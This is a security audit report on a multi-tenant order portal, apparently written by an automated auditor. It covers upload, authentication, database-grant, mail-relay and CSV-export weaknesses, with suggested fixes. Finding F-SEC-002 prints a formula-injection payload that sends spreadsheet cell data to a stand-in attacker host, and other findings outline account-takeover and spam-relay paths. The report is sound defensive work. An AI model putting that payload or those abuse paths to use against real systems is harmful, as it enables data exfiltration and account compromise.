# Security audit — run 2026-12-22-1701

Tip `1b1db92`. Method: static review of the whole application, weighted to
`015496f..main`; DB-free snippets; two HEAD requests against production.
No tests, database access, logins or form submits were made by this auditor.

**Counts: P0 0 · P1 0 · P2 6 · P3 7.**

## Built-in /security-review output

The skill was run first. Its diff (against `origin/production`, equal to
`main`) was empty, so it reported nothing. `git diff 015496f..main` was
reviewed by hand instead; the findings below come from that review.

## Findings

### F-SEC-001 — A client contact can add files to an order after it left DRAFT
- **Where**: `app/routers/attachments.py:97-110` (rule that is not enforced: `app/routers/orders.py:939-947`)
- **Severity**: P2
- **Auto-fixable**: yes
- **Description**: The upload form is offered to contacts in DRAFT only, and to staff except on CANCELLED orders. The POST handler checks only order ownership and `can_upload_files`. A client can post a changed drawing to a confirmed, in-production, closed or cancelled order. Staff may manufacture from a file that was not part of the agreement. The upload is audited and notified, and existing files are not overwritten, hence P2.
- **Suggested fix**: Move the rule into the service layer and refuse with 409/flash when it fails, for contacts and for staff on CANCELLED. Add a test per status.
- **Evidence**: Code reading; no status check exists between lines 91 and 165. The orchestrator is testing this live.

### F-SEC-002 — CSV formula injection in the tenant ZIP export
- **Where**: `app/services/tenant_export_service.py:60-66`; same pattern in `app/routers/orders.py:515`
- **Severity**: P2
- **Auto-fixable**: yes
- **Description**: Values are written without neutralising a leading `=`, `+`, `-`, `@`, tab or CR. Order titles and notes, item descriptions, comments, contact names and file names are written by external client contacts. The supplier's admin opens the export in Excel (the bundled README recommends it), and a planted `=HYPERLINK(...)` can show a deceptive link that sends neighbouring cells to an outside host when clicked. `/app/orders.csv` has no contact-controlled column; its only free-text cell is the customer name, which staff set, so the risk there is small.
- **Suggested fix**: One shared cell helper that prefixes `'` to text cells starting with those characters, used by both CSV writers. Leave numeric columns unchanged.
- **Evidence**: `_rows_to_csv` was called with a title `=HYPERLINK("https://evil.example/?d="&A2,"Detail")`; the formula came out intact, as did `+1` and `@SUM(1)`. Opening the file in Excel was not tested. The file is comma-separated, so Czech or German Excel may show each row as one cell until the user imports or splits it; the formula becomes active only after that.

### F-SEC-003 — Changing the portal password leaves the old password valid at /platform/login
- **Where**: `app/services/auth_service.py:433-462`, `:570-613`; both credentials are created at `app/platform/service.py:336` and `:346`
- **Severity**: P2
- **Auto-fixable**: no
- **Description**: Signup stores the same password on the tenant `User` and on the platform `Identity`. A later change or reset in the portal updates only `User` and bumps only its `session_version`. After an owner's password leaks and they change it in the portal, the attacker can still log in at `/platform/login` with the old one (or keep a platform cookie for up to 14 days) and use `/platform/switch/{slug}` to get a fresh TENANT_ADMIN session. The owner believes the account is secured.
- **Suggested fix**: Decide the model. Either sync the hash and bump `Identity.session_version` when a user with a linked member identity changes their password, or at least revoke platform sessions and tell the user that the platform password is separate. Core may not import `app.platform`, so use a hook.
- **Evidence**: Code reading. Neither function touches `Identity`; the switch checks membership and active flags, not password age. Not exercised live.

### F-SEC-004 — The app role can read the e-mail outbox and rewrite the audit log
- **Where**: `docker/postgres-init.sql:24-25`; `migrations/versions/1010_reliability.py:44`; `migrations/versions/0009_audit_events.py:115`
- **Severity**: P2
- **Auto-fixable**: yes (migration)
- **Description**: The bootstrap SQL sets `ALTER DEFAULT PRIVILEGES FOR ROLE portal ... GRANT SELECT, INSERT, UPDATE, DELETE ON TABLES TO portal_app`, so every table a migration creates later is granted to the app role automatically. No migration revokes it. Two documented guarantees are therefore false. (1) `email_outbox` is described as owner-only, but `portal_app` gets full access, and the table has no RLS. It holds recipient addresses of all tenants and, for unsent or failed mail, the context with reset and invitation links (failed rows are kept 30 days). (2) `audit_events` is described as append-only, but `portal_app` also gets UPDATE and DELETE inside its tenant. No route exposes this today; it removes the second barrier if an SQL injection or a missing filter ever appears.
- **Suggested fix**: New migration: `REVOKE ALL ON email_outbox FROM portal_app; REVOKE UPDATE, DELETE ON audit_events FROM portal_app;`, guarded by the role-exists check. Add a test using `has_table_privilege`. Also wipe `context` when a row is marked failed.
- **Evidence**: The grant is in the init file, which `docker-compose.prod.yml` mounts; `grep REVOKE` finds only the downgrade of 0003. The effective production grants are `unverified`. To check: `SELECT has_table_privilege('portal_app','email_outbox','SELECT'), has_table_privilege('portal_app','audit_events','DELETE');`

### F-SEC-005 — Staff and client invitations can be used as an unthrottled mail relay
- **Where**: `app/routers/customers.py:356`, `app/routers/tenant_admin.py:184`; unvalidated address at `app/services/auth_service.py:325` and `:385`
- **Severity**: P2
- **Auto-fixable**: yes
- **Description**: Neither invite route has a rate limit (only `/app/me/team/invite` has 20/hour). Current plans have no contact cap (`max_contacts` is NULL since migration 1011). Anyone who signs up and verifies one address can send any number of mails from the Assoluto domain, with a tenant name, client name and recipient name they chose, to addresses that never asked for them. Repeated abuse would damage the sending domain for all tenants. The address is also only stripped and lowercased, so `a@x.cz, b@y.cz` is accepted as one contact and one mail goes to every address in it; this multiplies the 20/hour limit on the team route too.
- **Suggested fix**: Validate with the same `validate_email` rule as signup in both service functions (move it to core), add a per-tenant daily invitation cap plus a per-IP limit, and set a tighter cap for new trial tenants.
- **Evidence**: Decorator grep over the routers. DB-free check: `EmailMessage` accepts `a@x.cz, b@y.cz` and the `getaddresses` step used by `smtplib.send_message` yields two recipients. A newline in the address is rejected with `ValueError`, so header injection is not possible.

### F-SEC-006 — Platform self-erase counts a never-accepted invitee as "another admin"
- **Where**: `app/platform/routers/gdpr.py:89-101`
- **Severity**: P2
- **Auto-fixable**: yes
- **Description**: `tenants_where_last_admin` accepts any active TENANT_ADMIN row as a replacement, without `password_hash IS NOT NULL`. The tenant-side twin has that condition (`app/routers/tenant_admin.py:86`, earlier LOGIC-9). An owner who invited a second admin who never accepted can erase themselves at `/platform/profile/delete`. The tenant is then left with nobody who can administer it, pay or cancel, and erasure cannot be undone.
- **Suggested fix**: Add `User.password_hash.is_not(None)` to the query, and a test with a pending admin invite.
- **Evidence**: Side-by-side reading of both queries. Not exercised live.

### F-SEC-007 — The public demo guard fails open on a database error
- **Where**: `app/demo/guard.py:372-376`, `:151-155`
- **Severity**: P3
- **Auto-fixable**: yes
- **Description**: When the demo-tenant lookup raises, the middleware treats the host as an ordinary tenant and `mail_suppressed` returns False. If the lookup fails but the route's own query succeeds, a blocked action (password change, invitation, export) or a mail from the demo passes. The lookup is cached, so the window is short and an attacker cannot easily cause it.
- **Suggested fix**: If the slug already matches the configured demo slug and the lookup fails, answer 503. Treat mail as suppressed when the lookup fails and a demo slug is configured, and let the outbox retry it.
- **Evidence**: Code reading.

### F-SEC-008 — Platform login reveals whether an account exists
- **Where**: `app/platform/service.py:99-106`
- **Severity**: P3
- **Auto-fixable**: yes
- **Description**: `AccountDisabled` is raised before the password is checked, so a wrong password still separates a disabled account from an unknown one (the tenant login was fixed for this earlier). For unknown addresses no Argon2 check runs, which leaves a timing difference. The 20/15 min limit reduces the value.
- **Suggested fix**: Verify the password first, then report the disabled state. Run a dummy hash check for unknown addresses on both logins.
- **Evidence**: Code reading; timing was not measured.

### F-SEC-009 — A client admin can learn that an address belongs to another client of the supplier
- **Where**: `app/routers/customer_team.py:120-121`; constraint at `app/models/customer.py:81`
- **Severity**: P3
- **Auto-fixable**: no
- **Description**: Contact e-mails are unique per tenant, not per customer. Inviting a competitor's address returns "A contact with the same email already exists.", which tells a client who else the supplier works with. A free address triggers a real invitation, so the probe is noisy, and it is limited to 20/hour and audited.
- **Suggested fix**: When the existing contact belongs to another customer, show a neutral message ("This address cannot be invited, contact your supplier") and notify the supplier.
- **Evidence**: Code reading.

### F-SEC-010 — Arbitrary text can be shown as a system message via `?error=` / `?notice=` (persisted)
- **Where**: `app/templates/_flash.html:9`, `:17`; most sensitive on `app/platform/routers/billing.py:311-312` and `:739-740`
- **Severity**: P3
- **Auto-fixable**: no
- **Description**: A link to the genuine domain can display up to 500 characters of attacker text in the application's own alert box. On the billing pages it could announce a "changed bank account". Output is escaped, so this is not XSS. The issue is known; the present mitigation only removes the parameter from the URL after display.
- **Suggested fix**: Start with the billing pages: accept message codes from a fixed list, or sign the message with a short-lived HMAC.
- **Evidence**: Template and route signatures.

### F-SEC-011 — Creating a tenant links a pre-existing, possibly unverified identity
- **Where**: `app/platform/service.py:83-85`, called from `app/platform/service.py:342` for `app/platform/routers/platform_admin.py:141`
- **Severity**: P3
- **Auto-fixable**: yes
- **Description**: If somebody already registered the new owner's address, `create_or_get_identity` returns that row, keeps its password, ignores `pre_verified`, and links it as TENANT_ADMIN. An attacker who registered the address in advance has a valid password for that identity. The verification gate still blocks them, so the attack also needs the real owner to click the verification mail.
- **Suggested fix**: In the operator path, refuse an existing unverified identity, or reset its password and bump `session_version`.
- **Evidence**: Code reading; the caller search was repeated and found no other callers.

### F-SEC-012 — Build and deploy accept unverified inputs
- **Where**: `Dockerfile:51`, `Dockerfile:40` and `:71`; `.github/workflows/deploy-production.yml:158`
- **Severity**: P3
- **Auto-fixable**: yes (Dockerfile part)
- **Description**: The Tailwind binary is downloaded and executed in the image build without a checksum, although Actions are pinned to SHAs. `uv sync` runs without `--locked`, so a lock file that does not match `pyproject.toml` is re-resolved silently. The SSH host key is checked only if the optional `DEPLOY_HOST_FINGERPRINT` secret is set.
- **Suggested fix**: Pin a SHA-256 per architecture, use `uv sync --locked`, and make the workflow fail when the fingerprint secret is empty.
- **Evidence**: File reading. Whether the secret is set is `unverified`.

### F-SEC-013 — The legacy rclone backup path can still ship plaintext dumps (old SEC-4, persisted, reduced)
- **Where**: `scripts/backup.sh:97`
- **Severity**: P3
- **Auto-fixable**: yes
- **Description**: The S3 off-site step refuses to run without `BACKUP_GPG_RECIPIENT`. The older `RCLONE_REMOTE` step has no such check and copies the whole backup directory, including `.sql.gz` files. An operator who sets only `RCLONE_REMOTE` sends every tenant's data out unencrypted, contrary to the published policy.
- **Suggested fix**: Apply the same refusal, or remove the legacy path.
- **Evidence**: Script reading. Whether production uses `RCLONE_REMOTE` is `unverified`.

### Minor note, not counted
`order_item_id` in `app/routers/attachments.py:156-173` is not checked against the order. It needs the UUID of a foreign item, so it is not practically exploitable; fix it together with F-SEC-001.

## Phase 2 invariants

| # | Check | Result |
|---|---|---|
| 1 | RLS isolation | PASS. Every core model with `tenant_id` uses `TenantMixin`, with a policy in migrations 0003-0009. Only one table was created since 1008 (`email_outbox`), intentionally without RLS; see F-SEC-004 |
| 2 | CSRF | PASS. Route table built from the running app object; the only unsafe-method route without it is the signed Stripe webhook |
| 3 | `read_session_for_tenant` | PASS. The one bare call outside the module, `app/deps.py:357`, compares the tenant itself |
| 4 | Single-use tokens | PASS by reading; `tests/test_token_replay.py` exists (not run) |
| 5 | Rate limits on public mail POSTs | PASS for signup, contact, both resets and verify-resend. Authenticated invites: F-SEC-005 |
| 6 | Secret leakage | PASS. Working-tree grep returns placeholders and test values only |
| 7 | Stripe signature before dispatch | PASS. An empty secret is refused at boot and in `verify_webhook` |
| 8 | Upload allow-list | PASS. Enforced before the S3 PUT; downloads forced to attachment |
| 9 | GDPR endpoints | PASS. Routes and test files exist for tenant, contact and platform (tests not run) |
| 10 | E-mail verification gate | PASS (`app/services/auth_service.py:160`) |
| 11 | Secure cookies | PASS. All setters pass a secure flag; the live `csrftoken` has `Secure` |
| 12 | Live headers | PASS on `/` and `/healthz`: HSTS, CSP with `frame-ancestors 'none'`, nosniff, X-Frame-Options; no `Server` header |

## Checked and found clean

- **Authorization**: every `/app` route needs a login; staff, admin and client-admin roles are enforced; order, item, attachment, asset, search, dashboard and activity-feed reads are scoped to the contact's own customer; internal comments stay internal.
- **Sessions**: archiving a customer, disabling a user and platform logout all end live sessions.
- **Tenant resolution and proxy trust**: `X-Tenant-Slug` is ignored in production by default. Caddy overwrites `X-Forwarded-For`, so rate-limit keys cannot be spoofed through it.
- **POHODA / Money XML**: escaped, admin-only, RLS session, no cross-customer leak.
- **PDF**: user text is XML-escaped before ReportLab; no `<img>` injection.
- **Thumbnails**: pixel cap, PDF timeout, access check before the ETag 304.
- **Stripe state machine**: tenant spoofing check, row lock, superseded and late events ignored, operator suspension never lifted by a payment.
- **Owner-role jobs**: the ones that write per tenant filter by `tenant_id` or by row id; retention is dry-run by default.
- **Error handlers**: `next` only from a same-host Referer and through the safe-path check.
- **CI**: least-privilege tokens, actions pinned to SHAs, no untrusted input in scripts. The container runs as a non-root user.
- **Earlier findings**: SEC-1, 2, 3, 5, 6, 7, 10 and 11 are fixed in code; SEC-9 now has a test; SEC-4 remains only as F-SEC-013. SEC-8 (mail to not-yet-accepted contacts) follows the documented notification rule. SEC-12 was compared only by cookie names, which match.

## Not verified

- Effective database grants in production (F-SEC-004) and the values of operator settings and GitHub secrets.
- Live behaviour of F-SEC-001, 003, 005 and 006; they rest on code reading.
- Test results: no test was run by this auditor. Dependency CVEs are covered by the orchestrator.
- Excel's behaviour for F-SEC-002 and login timing for F-SEC-008.
- `app/demo/seed.py`, `app/demo/landing.py`, `app/platform/activation.py` and most of `notification_service.py` were not read line by line.
